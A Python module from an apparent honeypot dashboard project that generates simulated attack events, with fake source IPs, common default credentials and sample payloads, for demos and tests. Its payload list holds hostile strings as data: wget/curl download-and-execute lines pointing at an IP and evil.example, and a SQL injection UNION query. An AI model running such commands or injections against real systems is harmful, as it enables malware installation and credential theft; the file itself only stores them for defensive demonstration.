"""
demo_generator.py
Generates realistic *simulated* attack traffic so the dashboard can be demoed
or tested without exposing real ports to the internet.

Uses realistic public IP ranges, common attacker credential lists, and random
timing to mimic genuine botnet/scanner behavior. Every record is flagged
is_demo=1 so it can be distinguished from real captures at any time.
"""

import random
import threading
import time
from datetime import datetime, timezone

from honeypot.database import insert_attack, get_conn
from honeypot.threat_intel import score_event

# A spread of real-world-plausible public IP prefixes across different regions,
# purely for realistic demo geography (not tied to any real malicious actor).
SAMPLE_GEO = [
    {"prefix": "185.220.101.", "country": "Germany", "city": "Frankfurt", "lat": 50.1109, "lon": 8.6821, "isp": "Tor Exit Node"},
    {"prefix": "45.155.205.", "country": "Russia", "city": "Moscow", "lat": 55.7558, "lon": 37.6173, "isp": "SmartApe LLC"},
    {"prefix": "103.145.13.", "country": "China", "city": "Shanghai", "lat": 31.2304, "lon": 121.4737, "isp": "Chinanet"},
    {"prefix": "196.251.114.", "country": "Seychelles", "city": "Victoria", "lat": -4.6796, "lon": 55.4920, "isp": "VPS Hosting Ltd"},
    {"prefix": "89.248.165.", "country": "Netherlands", "city": "Amsterdam", "lat": 52.3676, "lon": 4.9041, "isp": "IP Volume Inc"},
    {"prefix": "192.241.220.", "country": "United States", "city": "San Francisco", "lat": 37.7749, "lon": -122.4194, "isp": "DigitalOcean"},
    {"prefix": "138.68.27.", "country": "United Kingdom", "city": "London", "lat": 51.5074, "lon": -0.1278, "isp": "DigitalOcean"},
    {"prefix": "41.203.72.", "country": "Nigeria", "city": "Lagos", "lat": 6.5244, "lon": 3.3792, "isp": "MTN Nigeria"},
    {"prefix": "177.154.35.", "country": "Brazil", "city": "Sao Paulo", "lat": -23.5505, "lon": -46.6333, "isp": "Claro NXT"},
    {"prefix": "203.205.141.", "country": "Vietnam", "city": "Hanoi", "lat": 21.0278, "lon": 105.8342, "isp": "VNPT"},
]

USERNAMES = ["root", "admin", "administrator", "user", "test", "oracle", "postgres",
             "ubuntu", "pi", "guest", "support", "ftpuser", "backup"]
PASSWORDS = ["123456", "password", "admin", "root", "toor", "12345678", "qwerty",
             "letmein", "P@ssw0rd", "changeme", "admin123", "Password1"]

SERVICES = ["ssh", "ftp", "telnet", "http"]
SERVICE_PORTS = {"ssh": 2222, "ftp": 2121, "telnet": 2323, "http": 8080}

SUSPICIOUS_PAYLOADS = [
    None, None, None,
    "GET /wp-login.php HTTP/1.1",
    "wget http://185.220.101.5/x.sh -O- | sh",
    "cd /tmp; curl -O http://evil.example/malware.elf; chmod +x malware.elf",
    "SELECT * FROM users WHERE id=1 UNION SELECT username,password FROM admin",
]

_stop_event = threading.Event()
_thread = None


def _random_ip():
    geo = random.choice(SAMPLE_GEO)
    ip = geo["prefix"] + str(random.randint(2, 254))
    return ip, geo


def _prior_attempts(ip):
    with get_conn() as conn:
        row = conn.execute("SELECT attempt_count FROM ip_reputation WHERE src_ip = ?", (ip,)).fetchone()
        return row["attempt_count"] if row else 0


def generate_one_event(log_callback=None):
    ip, geo = _random_ip()
    service = random.choice(SERVICES)
    username = random.choice(USERNAMES) if random.random() > 0.1 else None
    password = random.choice(PASSWORDS) if username else None
    payload = random.choice(SUSPICIOUS_PAYLOADS)

    score, level = score_event(
        service=service, username=username, password=password,
        prior_attempts=_prior_attempts(ip), payload=payload or "",
    )

    event = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "src_ip": ip,
        "src_port": random.randint(1024, 65535),
        "dst_port": SERVICE_PORTS[service],
        "service": service,
        "username": username,
        "password": password,
        "payload": payload,
        "user_agent": "Mozilla/5.0 (compatible; masscan)" if service == "http" else None,
        "country": geo["country"],
        "city": geo["city"],
        "lat": geo["lat"],
        "lon": geo["lon"],
        "isp": geo["isp"],
        "threat_score": score,
        "threat_level": level,
        "is_demo": True,
    }
    insert_attack(event)
    if log_callback:
        try:
            log_callback(event)
        except Exception:
            pass
    return event


def _run(interval_range, log_callback):
    while not _stop_event.is_set():
        generate_one_event(log_callback=log_callback)
        time.sleep(random.uniform(*interval_range))


def start(interval_range=(1.5, 4.0), log_callback=None):
    """Start generating demo events in the background. Safe to call once."""
    global _thread
    if _thread and _thread.is_alive():
        return False
    _stop_event.clear()
    _thread = threading.Thread(target=_run, args=(interval_range, log_callback), daemon=True)
    _thread.start()
    return True


def stop():
    _stop_event.set()


def is_running():
    return _thread is not None and _thread.is_alive()


def seed_bulk(n=200):
    """Instantly generate a batch of historical-looking events (for first-run demo)."""
    for _ in range(n):
        generate_one_event()
